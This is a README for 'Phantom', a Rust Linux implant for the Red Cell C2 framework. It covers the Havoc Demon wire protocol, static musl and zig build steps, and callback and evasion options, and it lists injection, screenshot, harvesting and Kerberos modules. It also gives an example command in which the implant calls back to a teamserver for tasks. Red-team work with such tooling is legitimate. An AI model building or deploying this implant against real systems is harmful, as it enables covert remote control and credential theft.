# Phantom — Linux Rust Agent

Phantom is a Linux implant for Red Cell C2. It implements the Havoc Demon binary protocol
over HTTP, allowing it to check in to a running Red Cell teamserver and receive tasks.

## Protocol compatibility

Phantom uses the same Demon wire framing as the original Havoc agent:

- `0xDEADBEEF` magic value in every packet header
- AES-256-CTR encryption with per-agent session keys
- `DEMON_INIT` (command ID 99) registration handshake
- `COMMAND_GET_JOB` (1) polling loop
- `COMMAND_CHECKIN` (100) metadata report
- Monotonic CTR mode — the counter advances across packets rather than resetting

## Build

### Prerequisites

```bash
rustup target add x86_64-unknown-linux-musl
sudo apt-get install musl-tools musl-dev pkg-config libx11-dev libxext-dev
```

`musl-tools` 提供 musl-gcc 包装器；`libx11-dev` / `libxext-dev` 是截图功能
（x11-dl 运行期 dlopen libX11.so）需要的 X11 头文件。

### Release build (statically linked, x86_64 Linux)

```bash
cargo build --release -p phantom --target x86_64-unknown-linux-musl -j 8
```

产物路径：

```
target/x86_64-unknown-linux-musl/release/phantom
```

### Why musl instead of gnu

`x86_64-unknown-linux-gnu` 产物动态链接 glibc，换一台 glibc 版本更老的机器
（例如 Ubuntu 18.04 的 glibc 2.27）就可能起不来。`x86_64-unknown-linux-musl`
产物是纯静态，`ldd` 输出 `statically linked`，丢到任何 x86_64 Linux 上都能跑，
目标机不需要装任何运行库。对植入程序来说"一台机器编译、到处运行"比省几 MB 更重要。

实测验证（2026-10-23，Kali 7.1.5 虚拟机，rustc 1.99.1）：

```
$ file target/x86_64-unknown-linux-musl/release/phantom
ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), static-pie linked

$ ldd target/x86_64-unknown-linux-musl/release/phantom
        statically linked
```

产物 7863728 字节（约 7.5 MiB），未 strip；保留调试符号便于崩溃定位，
分发前需要缩体积可自行 `strip`。

### 非 Linux 主机：用 zig 交叉编译（不需要 Linux 机器）

Phantom 依赖 Linux 专有内核接口，而且这些依赖全部出现在**编译期**，
不能用运行时分支绕开。直接在本机 `cargo build` 必然失败：

- `libc::dlopen` / `libc::RTLD_LAZY` / `libc::dlsym` —— `command/inject/dlopen.rs`
- `/proc/sys/kernel/yama/ptrace_scope` —— `command/inject/ptrace.rs`
- `x11_dl::xlib::XOpenDisplay` —— `command/screenshot.rs`
- `libc::fork()` —— `sleep_obfuscate.rs`
- `/proc` 采集 —— `command/harvest.rs`、`kerberos/ops.rs`

在 Windows 本机实测报 `error[E0425]: cannot find function 'dlopen' in crate 'libc'`。

但这并不意味着必须有 Linux 机器。只要把 `--target` 指到 Linux，
`cfg(target_os = "linux")` 分支就会正常参与编译；缺的只是一个能产出
Linux ELF 的链接器。zig 自带的 `zig cc` 可以直接充当这个链接器，
并且自带 musl 静态 libc：

```powershell
# 一次性准备
rustup target add x86_64-unknown-linux-musl
pip install ziglang                      # 或从 ziglang.org 解压，把 zig 加入 PATH
setx ZIG "C:\Program Files\Python315\Lib\site-packages\ziglang\zig.exe"

# 每次构建
cargo zigbuild --release -p phantom --target x86_64-unknown-linux-musl -j 8
```

产物路径不变：

```
target/x86_64-unknown-linux-musl/release/phantom
```

实测（2026-11-20，Windows 11 + rustc 1.99.1 + zig 0.17.1）：43 秒完成，
产物 4,360,024 字节，`ELF64 x86-64`，无 `PT_INTERP` 段（纯静态），
拷到任意 x86_64 Linux 直接可执行。

`ZIG` 环境变量或 PATH 中的 zig 会被 SmartLink 的载荷生成器自动识别：
命中时界面里的 Phantom 构建会走 `cargo zigbuild` + musl 目标，
不再提示“只能由 Linux teamserver 构建”。

注意 workspace `Cargo.toml` 的 `default-members` 故意排除 phantom，
所以要用 `-p phantom`，不能用 `--workspace`。

### Build notes

- 首次全量构建约 5 分钟（8 核并行，400+ 依赖从零编译）。
- 编译日志里的 `libc::time_t` deprecation warning 来自 musl 1.2.0 的 64 位
  time_t 迁移，不影响功能。
- crates.io 索引在国内网络下极慢时，换清华 sparse 镜像：
  `registry = "sparse+https://mirrors.tuna.tsinghua.edu.cn/crates.io-index/"`

## Usage

```
phantom [OPTIONS]

Options:
  --server   <URL>        Teamserver callback URL  [env: PHANTOM_SERVER]
  --sleep    <ms>         Callback interval in milliseconds  [env: PHANTOM_SLEEP, default: 5000]
  --jitter   <pct>        Sleep jitter percentage 0-100  [env: PHANTOM_JITTER, default: 0]
  --kill-date <timestamp> Unix timestamp after which the agent exits  [env: PHANTOM_KILL_DATE]
  --cert-pin <PEM>        PEM-encoded server certificate for TLS pinning  [env: PHANTOM_CERT_PIN]
  -h, --help              Print this help message
```

Environment variables take precedence over defaults; CLI flags take precedence over
environment variables.

### Minimal example

```bash
./phantom --server http://192.168.1.10:40056/havoc
```

The agent registers once (`DEMON_INIT`), then polls for jobs at the configured interval.
On first checkin the agent will appear in the Red Cell client agent list.

## Architecture

```
main.rs           entry point — logging init, config load, run loop
config.rs         PhantomConfig — CLI + env var resolution
agent.rs          PhantomAgent — registration → poll → dispatch loop
protocol.rs       Demon packet builders and response parsers
transport.rs      HTTP transport backed by reqwest (rustls, optional cert pinning)
command.rs        task dispatch handlers (exec, exit, fs, process, network, …)
parser.rs         little-endian task payload parser helpers
error.rs          PhantomError type
```

## Tests

```bash
# unit and integration tests (no network required)
cargo test -p phantom

# end-to-end tests against a live teamserver (requires --features integration)
cargo test -p phantom --features integration
```
